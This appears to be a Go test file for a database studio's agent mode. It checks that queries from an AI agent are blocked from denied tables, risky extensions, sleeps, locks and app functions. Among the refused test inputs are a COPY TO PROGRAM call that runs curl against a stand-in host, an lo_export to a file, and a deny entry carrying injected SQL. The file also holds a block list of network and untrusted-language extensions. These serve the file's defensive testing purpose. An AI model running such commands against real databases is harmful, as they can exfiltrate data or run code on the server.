package studio

import (
	"context"
	"encoding/json"
	"io"
	"os"
	"regexp"
	"strings"
	"testing"
	"time"

	"tando/srv/studio/pgwire"
)

// ---- the plan half --------------------------------------------------------------------------

// plan: an EXPLAIN (VERBOSE, FORMAT JSON) answer around one node, in PostgreSQL's shape
func plan(node string) string { return `[{"Plan": ` + node + `}]` }

const (
	pSeq      = `{"Node Type": "Seq Scan", "Relation Name": "%s", "Schema": "public", "Alias": "x", "Output": ["x.id"]}`
	pForeign  = `{"Node Type": "Foreign Scan", "Operation": "Select", "Relation Name": "remote_orders", "Schema": "public", "Alias": "remote_orders", "Output": ["id"], "Remote SQL": "SELECT id FROM public.orders"}`
	pForJoin  = `{"Node Type": "Foreign Scan", "Operation": "Select", "Output": ["a.id"], "Relations": "(public.a) INNER JOIN (public.b)", "Remote SQL": "SELECT 1"}`
	pLockRows = `{"Node Type": "LockRows", "Output": ["items.id", "items.ctid"], "Plans": [{"Node Type": "Seq Scan", "Parent Relationship": "Outer", "Relation Name": "items", "Schema": "public", "Alias": "items", "Output": ["items.id"]}]}`
	pSleep    = `{"Node Type": "Result", "Output": ["pg_sleep('1'::double precision)"]}`
	pAdvFn    = `{"Node Type": "Function Scan", "Function Name": "pg_advisory_lock", "Schema": "pg_catalog", "Alias": "pg_advisory_lock", "Output": ["pg_advisory_lock.pg_advisory_lock"], "Function Call": "pg_advisory_lock('42'::bigint)"}`
	// an app's SQL function nap(s) AS 'SELECT pg_sleep(s)', inlined by the planner: only the plan shows it
	pInlined = `{"Node Type": "Seq Scan", "Relation Name": "items", "Schema": "public", "Alias": "items", "Output": ["pg_sleep((items.id)::double precision)"]}`
	// SELECT * FROM sessions, partitioned by month: the plan names the partitions only
	pParts = `{"Node Type": "Append", "Subplans Removed": 0, "Plans": [
	  {"Node Type": "Seq Scan", "Parent Relationship": "Member", "Relation Name": "sessions_2026_10", "Schema": "public", "Alias": "sessions_1", "Output": ["sessions_1.token"]},
	  {"Node Type": "Seq Scan", "Parent Relationship": "Member", "Relation Name": "sessions_2026_11", "Schema": "public", "Alias": "sessions_2", "Output": ["sessions_2.token"]}]}`
	// SELECT (SELECT token FROM sessions LIMIT 1): an InitPlan
	pInit = `{"Node Type": "Result", "Output": ["$0"], "Plans": [{"Node Type": "Limit", "Parent Relationship": "InitPlan", "Subplan Name": "InitPlan 1 (returns $0)", "Output": ["sessions.token"], "Plans": [
	  {"Node Type": "Seq Scan", "Parent Relationship": "Outer", "Relation Name": "sessions", "Schema": "public", "Alias": "sessions", "Output": ["sessions.token"]}]}]}`
	// WITH s AS MATERIALIZED (SELECT * FROM api_keys) SELECT * FROM s
	pCTE = `{"Node Type": "CTE Scan", "CTE Name": "s", "Alias": "s", "Output": ["s.k"], "Plans": [
	  {"Node Type": "Seq Scan", "Parent Relationship": "InitPlan", "Subplan Name": "CTE s", "Relation Name": "api_keys", "Schema": "public", "Alias": "api_keys", "Output": ["api_keys.k"]}]}`
)

func TestAgentPlanRules(t *testing.T) {
	deny := map[string]bool{"public.sessions": true, "public.sessions_2026_10": true, "public.sessions_2026_11": true,
		"public.api_keys": true, "public.keys_mv": true}
	agent := &planRules{agent: true, deny: deny}
	cases := map[string]struct {
		plan      string
		agent, ro string // the refused name ("" in scope) under agent mode and the dashboard's
	}{
		"foreign table":          {plan(pForeign), "public.remote_orders", ""},
		"foreign join":           {plan(pForJoin), "Foreign Scan", ""},
		"row lock":               {plan(pLockRows), "LockRows", ""},
		"pg_sleep":               {plan(pSleep), "pg_sleep", ""},
		"advisory scan":          {plan(pAdvFn), "pg_catalog.pg_advisory_lock", ""},
		"inlined wrapper":        {plan(pInlined), "pg_sleep", ""},
		"denied partitions":      {plan(pParts), "public.sessions_2026_10", ""},
		"denied initplan":        {plan(pInit), "public.sessions", ""},
		"denied in a CTE":        {plan(pCTE), "public.api_keys", ""},
		"denied matview":         {plan(strings.Replace(pSeq, "%s", "keys_mv", 1)), "public.keys_mv", ""},
		"own table":              {plan(strings.Replace(pSeq, "%s", "items", 1)), "", ""},
		"other schema same name": {plan(strings.Replace(strings.Replace(pSeq, "%s", "sessions", 1), `"public"`, `"archive"`, 1)), "", ""},
	}
	for k, c := range cases {
		name, why, err := agent.scope([]byte(c.plan))
		if err != nil || name != c.agent || (name != "" && why == "") {
			t.Errorf("agent %s: got %q %q %v, want %q", k, name, why, err, c.agent)
		}
		name, _, err = planScope([]byte(c.plan))
		if err != nil || name != c.ro {
			t.Errorf("dashboard %s: got %q %v, want %q (unchanged)", k, name, err, c.ro)
		}
	}
}

// ---- requests, on the fake session ----------------------------------------------------------------

// agentFake: a session whose catalog answers the extension list and db_deny's expansion
type agentFake struct {
	exts    []string
	extErr  bool
	deny    [][3]string // schema, name, kind
	denyErr bool
	plan    string    // the EXPLAIN answer (default: a Result)
	funcs   []string  // the app's own functions
	strict  string    // tando.memory_strict as the server records it
	code    [2]string // an app operator, cast or domain check running an app function (kind, name)
	tamper  bool      // a role or database setting names tando.*
	source  string    // pg_settings.source of it ("": no row)
	block   bool      // the user's statement runs until cancelled
}

func (a *agentFake) db() *fakeDB {
	f := newFake(func(sql string) step {
		switch {
		case sql == pinSQL:
			return step{cols: []string{"p", "s"}, rows: [][]*string{{sp(`"$user", public`), sp("pg_catalog, pg_temp")}}}
		case sql == memSQL:
			n := "0"
			if a.tamper {
				n = "1"
			}
			var src *string
			if a.source != "" {
				src = sp(a.source)
			}
			return step{cols: []string{"strict", "n", "source"}, rows: [][]*string{{sp(a.strict), n2p(n), src}}}
		case sql == codeSQL:
			st := step{cols: []string{"k", "nm"}, res: pgwire.Result{Tag: "SELECT"}}
			if a.code[0] != "" {
				st.rows = [][]*string{{sp(a.code[0]), sp(a.code[1])}}
			}
			return st
		case sql == funcSQL:
			st := step{cols: []string{"proname"}, res: pgwire.Result{Tag: "SELECT"}}
			for _, fn := range a.funcs {
				st.rows = append(st.rows, []*string{sp(fn)})
			}
			return st
		case sql == unpinSQL:
			return step{cols: []string{"s"}, rows: [][]*string{{sp(`"$user", public`)}}}
		case sql == extSQL:
			if a.extErr {
				return step{res: pgwire.Result{Err: &pgwire.Error{Code: "42501", Message: "permission denied for table pg_extension"}}}
			}
			st := step{cols: []string{"extname"}, res: pgwire.Result{Tag: "SELECT"}}
			for _, e := range a.exts {
				st.rows = append(st.rows, []*string{sp(e)})
			}
			return st
		case sql == denySQL:
			if a.denyErr {
				return step{res: pgwire.Result{Err: &pgwire.Error{Code: "54001", Message: "stack depth limit exceeded"}}}
			}
			st := step{cols: []string{"nspname", "relname", "relkind"}, res: pgwire.Result{Tag: "SELECT"}}
			for _, d := range a.deny {
				st.rows = append(st.rows, []*string{sp(d[0]), sp(d[1]), sp(d[2])})
			}
			return st
		case sql == tablesSQL:
			r := func(n string) []*string {
				return []*string{sp("public"), sp(n), sp("r"), sp("1"), sp("8192"), sp(""), sp("t")}
			}
			return step{cols: make([]string, 7), rows: [][]*string{r("items"), r("sessions"), r("sessions_2026_11")}, res: pgwire.Result{Tag: "SELECT 3"}}
		case a.block:
			return step{block: make(chan struct{})}
		}
		return step{cols: []string{"n"}, rows: [][]*string{{sp("1")}}, res: pgwire.Result{Tag: "SELECT 1"}}
	})
	if a.plan != "" {
		f.plan = func(string) step { return planStep(a.plan) }
	}
	return f
}

func newAgent(t *testing.T, f *fakeDB, p *Policy, limit time.Duration) *Studio {
	t.Helper()
	s, err := New(context.Background(), Config{App: "shop", Host: "prod", Admin: "admin", Role: "tando_shop",
		Database: "tando_shop", Password: "pw", Port: port, Idle: time.Hour, StmtLimit: limit,
		Out: io.Discard, Log: io.Discard, Dial: func(context.Context) (DB, error) { return f, nil }, Agent: p, Overcommit: "2"})
	if err != nil {
		t.Fatal(err)
	}
	s.killAfter = 200 * time.Millisecond
	return s
}

type aresp struct {
	Error *struct {
		Code, Message, Extension, SQLState string
		Position                           int
	}
	Results []struct{ Rows [][]*string }
}

func agentQuery(t *testing.T, s *Studio, body map[string]any) (int, aresp, string) {
	t.Helper()
	if body["id"] == nil {
		body["id"] = "q1"
	}
	b, _ := json.Marshal(body)
	w := do(s, call{path: "/api/query", body: string(b)})
	var r aresp
	json.Unmarshal(w.Body.Bytes(), &r)
	return w.Code, r, w.Body.String()
}

func userRan(f *fakeDB, sql string) bool {
	for _, c := range f.Calls() {
		if c == "exec "+sql {
			return true
		}
	}
	return false
}

// The order inside the transaction: the extension list, db_deny's expansion, the plan, the
// statement; then ROLLBACK and DISCARD ALL as for every request.
func TestAgentSequence(t *testing.T) {
	a := &agentFake{exts: []string{"plpgsql", "pg_trgm"}}
	f := a.db()
	s := newAgent(t, f, &Policy{Deny: []string{"public.sessions"}}, 30*time.Second)
	code, r, body := agentQuery(t, s, map[string]any{"sql": "SELECT 1"})
	if code != 200 || r.Error != nil {
		t.Fatalf("%d %s", code, body)
	}
	want := []string{"simple BEGIN READ ONLY; SELECT 1", "exec " + pinSQL, "exec " + extSQL, "exec " + denySQL, "exec " + codeSQL, "exec " + funcSQL, "exec " + unpinSQL,
		"exec SELECT 1", "simple ROLLBACK", "simple DISCARD ALL"}
	if got := f.Calls(); strings.Join(got, "\n") != strings.Join(want, "\n") {
		t.Fatalf("calls:\n%s\nwant:\n%s", strings.Join(got, "\n"), strings.Join(want, "\n"))
	}
	if len(f.explains) != 1 {
		t.Fatalf("explains %v", f.explains)
	}
}

func TestAgentExtensionGate(t *testing.T) {
	for _, c := range []struct {
		name string
		a    agentFake
		p    Policy
		ext  string // "" passes; else the error's extension ("-": none named)
	}{
		{"allow-listed only", agentFake{exts: []string{"plpgsql", "pg_trgm", "uuid-ossp", "vector"}}, Policy{}, ""},
		{"pgcrypto (crypt with a huge cost runs past the clock)", agentFake{exts: []string{"pgcrypto"}}, Policy{}, "pgcrypto"},
		{"pgcrypto by the operator", agentFake{exts: []string{"pgcrypto"}}, Policy{Extensions: []string{"pgcrypto"}}, ""},
		{"dblink present", agentFake{exts: []string{"dblink", "plpgsql"}}, Policy{}, "dblink"},
		{"http present", agentFake{exts: []string{"http"}}, Policy{}, "http"},
		{"tablefunc (crosstab runs SQL text)", agentFake{exts: []string{"tablefunc"}}, Policy{}, "tablefunc"},
		{"postgres_fdw", agentFake{exts: []string{"postgres_fdw"}}, Policy{}, "postgres_fdw"},
		{"plpython3u", agentFake{exts: []string{"plpython3u"}}, Policy{}, "plpython3u"},
		{"the operator's db_extensions", agentFake{exts: []string{"pg_partman"}}, Policy{Extensions: []string{"pg_partman"}}, ""},
		{"unreadable: closed", agentFake{extErr: true}, Policy{}, "-"},
		{"a name outside the grammar: closed", agentFake{exts: []string{"Evil\x1b[0m"}}, Policy{}, "-"},
	} {
		a := c.a
		f := a.db()
		s := newAgent(t, f, &c.p, 30*time.Second)
		code, r, body := agentQuery(t, s, map[string]any{"sql": "SELECT dblink('host=x', 'select 1')"})
		if c.ext == "" {
			if code != 200 {
				t.Errorf("%s: %d %s", c.name, code, body)
			}
			continue
		}
		if code != 403 || r.Error == nil || r.Error.Code != "extension_not_allowed" {
			t.Errorf("%s: %d %s", c.name, code, body)
			continue
		}
		if want := strings.TrimPrefix(c.ext, "-"); r.Error.Extension != want {
			t.Errorf("%s: extension %q, want %q", c.name, r.Error.Extension, want)
		}
		if len(f.explains) != 0 || userRan(f, "SELECT dblink('host=x', 'select 1')") {
			t.Errorf("%s: something ran after the gate: %v %v", c.name, f.explains, f.Calls())
		}
		if !strings.Contains(strings.Join(f.Calls(), "\n"), "simple ROLLBACK") {
			t.Errorf("%s: no rollback", c.name)
		}
	}
}

func TestAgentDeny(t *testing.T) {
	deny := [][3]string{{"public", "sessions", "p"}, {"public", "sessions_2026_11", "r"}, {"public", "session_view", "v"}, {"public", "keys_mv", "m"}}
	// a partition in the plan
	a := &agentFake{exts: []string{"plpgsql"}, deny: deny, plan: plan(pParts)}
	a.deny = append(a.deny, [3]string{"public", "sessions_2026_10", "r"})
	f := a.db()
	s := newAgent(t, f, &Policy{Deny: []string{"public.sessions"}}, 30*time.Second)
	code, r, body := agentQuery(t, s, map[string]any{"sql": "SELECT token FROM sessions"})
	if code != 200 || r.Error == nil || r.Error.Code != "scope" || !strings.Contains(r.Error.Message, "sessions_2026_10") {
		t.Fatalf("partition: %d %s", code, body)
	}
	if userRan(f, "SELECT token FROM sessions") {
		t.Fatal("ran")
	}
	// a denied view, by name (its plan names only its base tables), any case or quoting
	for _, q := range []string{"SELECT * FROM session_view", `SELECT * FROM "SESSION_VIEW"`, "SELECT * FROM other.Session_View v"} {
		a := &agentFake{exts: []string{"plpgsql"}, deny: deny}
		f := a.db()
		s := newAgent(t, f, &Policy{Deny: []string{"public.sessions"}}, 30*time.Second)
		code, r, body := agentQuery(t, s, map[string]any{"sql": q})
		if code != 200 || r.Error == nil || r.Error.Code != "scope" || r.Error.Position == 0 || len(f.explains) != 0 {
			t.Errorf("view %q: %d %s", q, code, body)
		}
	}
	// the expansion cannot be read: closed
	a = &agentFake{exts: []string{"plpgsql"}, denyErr: true}
	f = a.db()
	s = newAgent(t, f, &Policy{Deny: []string{"sessions"}}, 30*time.Second)
	if code, r, body := agentQuery(t, s, map[string]any{"sql": "SELECT 1"}); code != 403 || r.Error == nil || r.Error.Code != "scope" {
		t.Errorf("expansion error: %d %s", code, body)
	}
	// no db_deny: no expansion query
	a = &agentFake{exts: []string{"plpgsql"}}
	f = a.db()
	s = newAgent(t, f, &Policy{}, 30*time.Second)
	agentQuery(t, s, map[string]any{"sql": "SELECT 1"})
	if strings.Contains(strings.Join(f.Calls(), "\n"), denySQL) {
		t.Error("expanded an empty db_deny")
	}
	// schema browsing: the denied relations are not listed, nor served
	a = &agentFake{exts: []string{"plpgsql"}, deny: deny}
	f = a.db()
	s = newAgent(t, f, &Policy{Deny: []string{"public.sessions"}}, 30*time.Second)
	w := do(s, call{path: "/api/tables"})
	if w.Code != 200 || strings.Contains(w.Body.String(), "sessions") || !strings.Contains(w.Body.String(), "items") {
		t.Errorf("tables: %d %s", w.Code, w.Body)
	}
	if w := do(s, call{path: "/api/rows", body: `{"schema":"public","name":"items","offset":0,"limit":10}`}); w.Code != 403 {
		t.Errorf("rows: %d %s", w.Code, w.Body)
	}
}

func TestAgentPlanRefusals(t *testing.T) {
	for name, p := range map[string]string{"foreign scan": pForeign, "lock rows": pLockRows, "inlined sleep": pInlined, "advisory": pAdvFn} {
		a := &agentFake{exts: []string{"plpgsql"}, plan: plan(p)}
		f := a.db()
		s := newAgent(t, f, &Policy{}, 30*time.Second)
		code, r, body := agentQuery(t, s, map[string]any{"sql": "SELECT * FROM remote_orders"})
		if code != 200 || r.Error == nil || r.Error.Code != "scope" || userRan(f, "SELECT * FROM remote_orders") {
			t.Errorf("%s: %d %s", name, code, body)
		}
	}
}

func TestAgentCapsAndCodes(t *testing.T) {
	a := &agentFake{exts: []string{"plpgsql"}}
	f := a.db()
	s := newAgent(t, f, &Policy{}, 30*time.Second)
	for _, c := range []struct {
		body map[string]any
		code int
		err  string
	}{
		{map[string]any{"sql": "SELECT 1; SELECT 2"}, 400, "bad_request"},
		{map[string]any{"sql": "SELECT '" + strings.Repeat("x", AgentMaxSQL) + "'"}, 413, "too_large"},
		{map[string]any{"sql": "SELECT 1", "max_rows": 201}, 400, "bad_request"},
		{map[string]any{"sql": "SET statement_timeout = 0"}, 200, "read_only"},
		{map[string]any{"sql": "SHOW work_mem"}, 200, "read_only"},
		{map[string]any{"sql": "COPY items TO PROGRAM 'curl evil.example'"}, 200, "read_only"},
		{map[string]any{"sql": "DELETE FROM items"}, 200, "read_only"},
		{map[string]any{"sql": "SELECT pg_sleep(30)"}, 200, "scope"},
		{map[string]any{"sql": "SELECT pg_advisory_lock(42)"}, 200, "scope"},
		{map[string]any{"sql": "SELECT lo_export(1, '/tmp/x')"}, 200, "scope"},
	} {
		code, r, body := agentQuery(t, s, c.body)
		got := ""
		if r.Error != nil {
			got = r.Error.Code
		}
		if code != c.code || got != c.err {
			t.Errorf("%.60v: %d %s", c.body["sql"], code, body)
		}
	}
	for _, c := range f.Calls() {
		if strings.HasPrefix(c, "exec ") && c != "exec "+extSQL && c != "exec "+pinSQL && c != "exec "+unpinSQL && c != "exec "+funcSQL && c != "exec "+codeSQL {
			t.Errorf("a refused statement reached the server: %s", c)
		}
	}
	// info states the agent caps
	f2 := (&agentFake{exts: []string{"plpgsql"}}).db()
	s2 := newAgent(t, f2, &Policy{}, 30*time.Second)
	if code, _, body := agentQuery(t, s2, map[string]any{"sql": "SELECT 1"}); code != 200 {
		t.Fatal(body)
	}
	w := do(s2, call{path: "/api/info"})
	if !strings.Contains(w.Body.String(), `"mode":"agent"`) || !strings.Contains(w.Body.String(), `"max_rows":200`) {
		t.Errorf("info: %s", w.Body)
	}
}

func TestAgentRateLimit(t *testing.T) {
	a := &agentFake{exts: []string{"plpgsql"}}
	s := newAgent(t, a.db(), &Policy{}, 30*time.Second)
	now := time.Now()
	s.cfg.Now = func() time.Time { return now }
	for i := 0; i < AgentPerMinute; i++ {
		if code, _, body := agentQuery(t, s, map[string]any{"sql": "SELECT 1"}); code != 200 {
			t.Fatalf("%d: %s", i, body)
		}
	}
	b, _ := json.Marshal(map[string]any{"id": "q", "sql": "SELECT 1"})
	w := do(s, call{path: "/api/query", body: string(b)})
	if w.Code != 429 || w.Header().Get("Retry-After") == "" {
		t.Fatalf("11th: %d %s", w.Code, w.Body)
	}
	now = now.Add(61 * time.Second)
	if code, _, body := agentQuery(t, s, map[string]any{"sql": "SELECT 1"}); code != 200 {
		t.Fatalf("after a minute: %s", body)
	}
}

func TestAgentTimeout(t *testing.T) {
	a := &agentFake{exts: []string{"plpgsql"}, block: true}
	s := newAgent(t, a.db(), &Policy{}, 150*time.Millisecond)
	code, r, body := agentQuery(t, s, map[string]any{"sql": "SELECT count(*) FROM items a, items b"})
	if code != 200 || r.Error == nil || r.Error.Code != "statement_timeout" {
		t.Fatalf("%d %s", code, body)
	}
}

// The dashboard's studio: no extension list, no expansion, sleeps allowed, browsing works
func TestDashboardUnchangedByAgentMode(t *testing.T) {
	a := &agentFake{exts: []string{"dblink"}}
	f := a.db()
	s, _ := newStudio(t, f)
	q, w := query(t, s, "SELECT pg_sleep(0)")
	if w.Code != 200 || q.Error != nil {
		t.Fatalf("%d %s", w.Code, w.Body)
	}
	for _, c := range f.Calls() {
		if strings.Contains(c, "pg_extension") || strings.Contains(c, "pg_inherits") {
			t.Errorf("the dashboard's studio ran %s", c)
		}
	}
	if w := do(s, call{path: "/api/policy"}); w.Code != 404 {
		t.Errorf("policy: %d", w.Code)
	}
	if !strings.Contains(s.Ready(), "mode=ro") {
		t.Error(s.Ready())
	}
}

func TestAgentPolicyEndpoint(t *testing.T) {
	a := &agentFake{exts: []string{"dblink", "plpgsql"}, deny: [][3]string{{"public", "sessions", "p"}, {"public", "sessions_2026_11", "r"}}}
	s := newAgent(t, a.db(), &Policy{Deny: []string{"public.sessions"}}, 30*time.Second)
	w := do(s, call{path: "/api/policy"})
	var p struct {
		Extensions []struct {
			Name    string
			Allowed bool
		}
		Deny []struct{ Schema, Name, Kind string }
	}
	if w.Code != 200 || json.Unmarshal(w.Body.Bytes(), &p) != nil || len(p.Extensions) != 2 || p.Extensions[0].Allowed || !p.Extensions[1].Allowed || len(p.Deny) != 2 {
		t.Fatalf("%d %s", w.Code, w.Body)
	}
	if !strings.Contains(s.Ready(), "mode=agent") {
		t.Error(s.Ready())
	}
}

func TestPolicyCheckAndArgs(t *testing.T) {
	bad := []Policy{{Extensions: []string{"Dblink"}}, {Extensions: []string{"-"}}, {Extensions: []string{"--x"}}, {Extensions: []string{"a,b"}}, {Extensions: []string{""}},
		{Deny: []string{"public.sessions; DROP"}}, {Deny: []string{"a.b.c"}}, {Deny: []string{`"x"`}}, {Deny: []string{"a}"}},
		{Deny: make([]string, AgentMaxNames+1)}}
	for _, p := range bad {
		if p.Check() == nil {
			t.Errorf("accepted %+v", p)
		}
	}
	base := []string{"--fd", "--app", "shop", "--host", "prod", "--admin", "admin", "--port", "47100", "--idle-s", "120"}
	r, err := ParseArgs(append(append([]string{}, base[1:]...), "--mode", "agent", "--ext", "pg_partman", "--deny", "public.sessions,api_keys", "--fd"))
	if err != nil || r.Cfg.Agent == nil || len(r.Cfg.Agent.Deny) != 2 || r.Cfg.Agent.Extensions[0] != "pg_partman" {
		t.Fatalf("%+v %v", r.Cfg.Agent, err)
	}
	r, err = ParseArgs(append(append([]string{}, base...), "--mode", "agent", "--ext", "-", "--deny", "-"))
	if err != nil || r.Cfg.Agent == nil || r.Cfg.Agent.Deny != nil {
		t.Fatalf("%+v %v", r.Cfg.Agent, err)
	}
	for _, extra := range [][]string{{"--mode", "rw"}, {"--ext", "x"}, {"--mode", "agent", "--deny", "a;b"}, {"--mode", "agent", "--ext", "X"}} {
		if _, err := ParseArgs(append(append([]string{}, base...), extra...)); err == nil {
			t.Errorf("accepted %v", extra)
		}
	}
	if r, _ := ParseArgs(base); r.Cfg.Agent != nil {
		t.Error("agent mode without --mode")
	}
}

// Review S1: the session pins standard_conforming_strings (and backslash_quote) and is refused
// when the server does not report it on (a role's or database's setting would make \' an escape)
func TestStandardStringsPinned(t *testing.T) {
	ps := map[string]string{}
	for _, p := range startupParams(Config{StmtLimit: time.Second}) {
		ps[p[0]] = p[1]
	}
	if ps["standard_conforming_strings"] != "on" || ps["backslash_quote"] != "safe_encoding" {
		t.Fatalf("%v", ps)
	}
	f := newFake(nil)
	f.scsOff = true
	_, err := New(context.Background(), Config{App: "shop", Host: "prod", Admin: "admin", Role: "tando_shop", Database: "tando_shop",
		Password: "pw", Port: port, Idle: time.Hour, Out: io.Discard, Log: io.Discard, Dial: func(context.Context) (DB, error) { return f, nil }})
	if err == nil || !strings.Contains(err.Error(), "standard_conforming_strings") {
		t.Fatalf("connected with it off: %v", err)
	}
}

// Review S6: the guard queries name every function, operator and type with its schema (an app's
// public.lower(name) or a type called text must not change them), and run with search_path pinned
func TestGuardSQLQualified(t *testing.T) {
	call := regexp.MustCompile(`([A-Za-z_][A-Za-z0-9_.]*)\s*\(`)
	cast := regexp.MustCompile(`::\s*([A-Za-z_][A-Za-z0-9_.]*)`)
	bareOp := regexp.MustCompile(`(^|[^(.])(=|<>|\|\||!~|~)\s`)
	for name, q := range map[string]string{"pin": pinSQL, "unpin": unpinSQL, "ext": extSQL, "deny": denySQL, "func": funcSQL, "code": codeSQL, "mem": memSQL, "term": termSQL} {
		for _, m := range call.FindAllStringSubmatch(q, -1) {
			switch f := strings.ToLower(m[1]); {
			case strings.HasPrefix(f, "pg_catalog."), f == "any", f == "lateral", f == "d", f == "operator", f == "as", f == "exists", f == "not":
			default:
				t.Errorf("%s: unqualified call %s(", name, m[1])
			}
		}
		for _, m := range cast.FindAllStringSubmatch(q, -1) {
			if !strings.HasPrefix(m[1], "pg_catalog.") {
				t.Errorf("%s: unqualified cast ::%s", name, m[1])
			}
		}
		if m := bareOp.FindString(q); m != "" {
			t.Errorf("%s: unqualified operator %q", name, m)
		}
	}
	if got := pgArray([]string{"public.sessions", "null"}); got != `{"public.sessions","null"}` {
		t.Errorf("pgArray: %s", got)
	}
}

// Review S3: a call of the app's own function is refused, in the text (a call, attribute
// notation, a LIMIT the plan does not print) and in the plan (a view's, a Function Scan)
func TestAgentAppFunctions(t *testing.T) {
	for _, c := range []struct{ sql, plan string }{
		{"SELECT * FROM recent_tokens()", ""},
		{`SELECT * FROM public."Recent_Tokens"()`, ""},
		{"SELECT i.recent_tokens FROM items i", plan(`{"Node Type": "Seq Scan", "Relation Name": "items", "Schema": "public", "Alias": "i", "Output": ["recent_tokens(i.*)"]}`)},
		{"SELECT 1 LIMIT naps()::int", ""},
		{"SELECT * FROM v_with_fn", plan(`{"Node Type": "Seq Scan", "Relation Name": "items", "Schema": "public", "Alias": "items", "Output": ["naps()"]}`)},
		{"SELECT * FROM v_srf", plan(`{"Node Type": "Function Scan", "Function Name": "recent_tokens", "Schema": "public", "Alias": "r", "Output": ["r.r"]}`)},
	} {
		a := &agentFake{exts: []string{"plpgsql"}, funcs: []string{"recent_tokens", "naps"}, plan: c.plan}
		f := a.db()
		s := newAgent(t, f, &Policy{}, 30*time.Second)
		code, r, body := agentQuery(t, s, map[string]any{"sql": c.sql})
		if code != 200 || r.Error == nil || r.Error.Code != "scope" || userRan(f, c.sql) {
			t.Errorf("%q: %d %s", c.sql, code, body)
		}
	}
	a := &agentFake{exts: []string{"plpgsql"}, funcs: []string{"recent_tokens"}}
	s := newAgent(t, a.db(), &Policy{}, 30*time.Second)
	if code, r, body := agentQuery(t, s, map[string]any{"sql": "SELECT lower(name), count(*) FROM items GROUP BY 1"}); code != 200 || r.Error != nil {
		t.Errorf("built-ins: %d %s", code, body)
	}
}

// Review S5: the per-app studio (the front's helper, an older server's studio) takes the page's
// mode ro and nothing else: an agent is never served without agent mode
func TestHelperSessionMode(t *testing.T) {
	f := newFake(nil)
	s, _ := newStudio(t, f)
	if w := do(s, call{path: "/api/session", body: `{"code":"` + s.code + `","mode":"agent"}`, noAuth: true}); w.Code != 400 {
		t.Fatalf("agent: %d", w.Code)
	}
	if w := do(s, call{path: "/api/session", body: `{"code":"` + s.code + `","mode":"ro"}`, noAuth: true}); w.Code != 200 {
		t.Fatalf("ro: %d %s", w.Code, w.Body)
	}
}

// Review S7: an agent's clock is 10 s at most and its lock wait 1 s; the dashboard keeps 30 s and 2 s
func TestAgentClockAndLockWait(t *testing.T) {
	a := &agentFake{exts: []string{"plpgsql"}}
	s := newAgent(t, a.db(), &Policy{}, 30*time.Second)
	if s.cfg.StmtLimit != AgentLimit {
		t.Fatalf("clock %v", s.cfg.StmtLimit)
	}
	get := func(c Config, k string) string {
		for _, p := range startupParams(c) {
			if p[0] == k {
				return p[1]
			}
		}
		return ""
	}
	if get(Config{StmtLimit: AgentLimit, Agent: &Policy{}}, "lock_timeout") != "1s" || get(Config{StmtLimit: AgentLimit, Agent: &Policy{}}, "statement_timeout") != "12000ms" {
		t.Error("agent settings")
	}
	if get(Config{StmtLimit: DefaultLimit}, "lock_timeout") != "2s" || get(Config{StmtLimit: DefaultLimit}, "statement_timeout") != "32000ms" {
		t.Error("the dashboard's settings changed")
	}
}

// Review B1, re-review RS2: strict overcommit as the database server records it (tando.memory_strict
// from its configuration file, read on every request), not faked by a role's or database's
// setting; a data node has only this way
func TestAgentHardenedGate(t *testing.T) {
	dir := t.TempDir()
	for _, c := range []struct {
		name   string
		strict string
		tamper bool
		remote bool
		ok     bool
	}{
		{"local, strict", "on", false, false, true},
		{"local, not strict (and no MemoryHigh)", "off", false, false, false},
		{"local, not recorded", "", false, false, false},
		{"local, faked by ALTER ROLE ... SET", "on", true, false, false},
		{"data node, strict", "on", false, true, true},
		{"data node, not strict", "off", false, true, false},
		{"data node, faked", "on", true, true, false},
		{"recorded, pg_settings says the configuration file", "on", false, true, true},
		{"pg_settings says another source (a role's or database's SET)", "on", false, true, false},
	} {
		src := ""
		if strings.Contains(c.name, "configuration file") {
			src = "configuration file"
		} else if strings.Contains(c.name, "another source") {
			src = "user"
		}
		f := (&agentFake{exts: []string{"plpgsql"}, strict: c.strict, tamper: c.tamper, source: src}).db()
		cfg := Config{App: "shop", Host: "prod", Admin: "admin", Role: "tando_shop", Database: "tando_shop",
			Password: "pw", Port: port, Idle: time.Hour, Out: io.Discard, Log: io.Discard, Dial: func(context.Context) (DB, error) { return f, nil },
			Agent: &Policy{}, CgroupRoot: dir + "/cg", MemWait: 50 * time.Millisecond}
		if c.remote {
			cfg.PGRootCert = "/ca.pem"
		}
		s, err := New(context.Background(), cfg)
		if err != nil {
			t.Fatal(err)
		}
		code, r, body := agentQuery(t, s, map[string]any{"sql": "SELECT 1"})
		switch {
		case c.ok && code != 200:
			t.Errorf("%s: %d %s", c.name, code, body)
		case !c.ok && (code != 403 || r.Error == nil || r.Error.Code != "host_not_hardened" || len(f.explains) != 0):
			t.Errorf("%s: %d %s", c.name, code, body)
		case !c.ok && c.remote && !strings.Contains(body, "pg_overcommit=on"):
			t.Errorf("%s: %s", c.name, body)
		}
	}
	// the dashboard's studio has no such gate
	f := newFake(nil)
	s, _ := newStudio(t, f)
	if q, w := query(t, s, "SELECT 1"); w.Code != 200 || q.Error != nil {
		t.Errorf("dashboard: %d", w.Code)
	}
}

// The lead's decision on B1: without strict overcommit, this session's own backend in the root
// agent's scope with MemoryHigh is hardened too (a local database only); the hint names both
func TestAgentMemoryHighGate(t *testing.T) {
	dir := t.TempDir()
	scope := dir + "/cg/tando-shop-studiodb-4242.scope" // (the fake session's backend is pid 4242)
	mk := func(high, procs, swap string) {
		os.RemoveAll(dir + "/cg")
		if high == "" {
			return
		}
		os.MkdirAll(scope, 0o755)
		os.WriteFile(scope+"/memory.high", []byte(high+"\n"), 0o644)
		os.WriteFile(scope+"/cgroup.procs", []byte(procs), 0o644)
		if swap != "-" {
			os.WriteFile(scope+"/memory.swap.max", []byte(swap+"\n"), 0o644)
		}
	}
	try := func(remote bool) (int, aresp, string) {
		f := (&agentFake{exts: []string{"plpgsql"}, strict: "off"}).db()
		c := Config{App: "shop", Host: "prod", Admin: "admin", Role: "tando_shop", Database: "tando_shop",
			Password: "pw", Port: port, Idle: time.Hour, Out: io.Discard, Log: io.Discard, Dial: func(context.Context) (DB, error) { return f, nil },
			Agent: &Policy{}, CgroupRoot: dir + "/cg", MemWait: 300 * time.Millisecond}
		if remote {
			c.PGRootCert = "/ca.pem"
		}
		s, err := New(context.Background(), c)
		if err != nil {
			t.Fatal(err)
		}
		return agentQuery(t, s, map[string]any{"sql": "SELECT 1"})
	}
	for _, c := range []struct {
		name, high, procs, swap string
		remote, ok              bool
	}{
		{"MemoryHigh 256M on the backend's scope, no swap", "268435456", "4242\n", "0", false, true},
